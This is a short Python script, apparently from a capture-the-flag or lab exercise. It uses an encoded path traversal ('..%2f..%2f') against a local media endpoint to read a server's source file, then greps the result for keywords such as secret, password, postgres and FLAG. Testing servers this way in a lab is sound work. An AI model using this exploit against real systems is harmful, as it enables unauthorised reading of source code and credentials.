import urllib.request, json, re
u='http://127.0.0.1:8890/media/..%2f..%2frange_server.py'
d=json.load(urllib.request.urlopen(u))
c=d['content']
print("chars:", len(c), "bytes:", d['bytes'])
for kw in ['secret','SECRET','MEDIA_ROOT','FILES_ROOT','def _media','/media','password','postgres','FLAG','PATH_TRAVERSAL','normpath','join(']:
    for m in re.finditer(re.escape(kw), c):
        ln = c.count('\n',0,m.start())+1
        line = c.split('\n')[ln-1]
        print(ln, '|', line.strip()[:160])
    print('---', kw)
